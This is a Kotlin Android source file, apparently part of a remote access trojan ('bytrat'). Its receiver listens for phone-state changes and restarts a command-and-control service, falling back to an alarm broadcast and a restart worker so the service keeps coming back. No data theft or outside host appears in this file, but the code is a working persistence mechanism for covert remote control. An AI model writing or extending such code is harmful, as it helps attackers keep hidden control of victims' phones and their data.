package com.bytrat.core.bg

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Binder
import android.telephony.TelephonyManager

class PhoneStateReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val action = intent.action ?: return
        if (action != TelephonyManager.ACTION_PHONE_STATE_CHANGED &&
            action != "android.telephony.action.PHONE_STATE_CHANGED") return
        // A signature permission stops app spam, but a stale/blank extra should
        // not start the whole cascade either (A-F57).
        if (!PhoneStateGate.accept(intent.getStringExtra(TelephonyManager.EXTRA_STATE))) return

        try {
            val uid = Binder.getCallingUid()
            if (uid >= 10000) {
                val pkg = context.packageManager.getNameForUid(uid)
                if (pkg != null && pkg != context.packageName) return
            }
        } catch (_: Exception) {}

        if (CommandControlService.isRunning) return

        var started = false
        try {
            CommandControlService.start(context)
            started = true
        } catch (_: Exception) {}

        if (started) return

        try {
            context.sendBroadcast(
                Intent(context, AlarmeReceiver::class.java).setAction(AlarmeReceiver.ACTION)
            )
        } catch (_: Exception) {}
        try { RestartWorker.enqueueNow(context, "phone_state") } catch (_: Exception) {}
    }
}

/** Only the three real telephony transitions may wake the stack. */
internal object PhoneStateGate {

    // Literals: the SDK constants are not usable from local JVM tests.
    private const val RINGING = "RINGING"
    private const val OFFHOOK = "OFFHOOK"
    private const val IDLE = "IDLE"

    fun accept(state: String?): Boolean =
        state == RINGING || state == OFFHOOK || state == IDLE
}
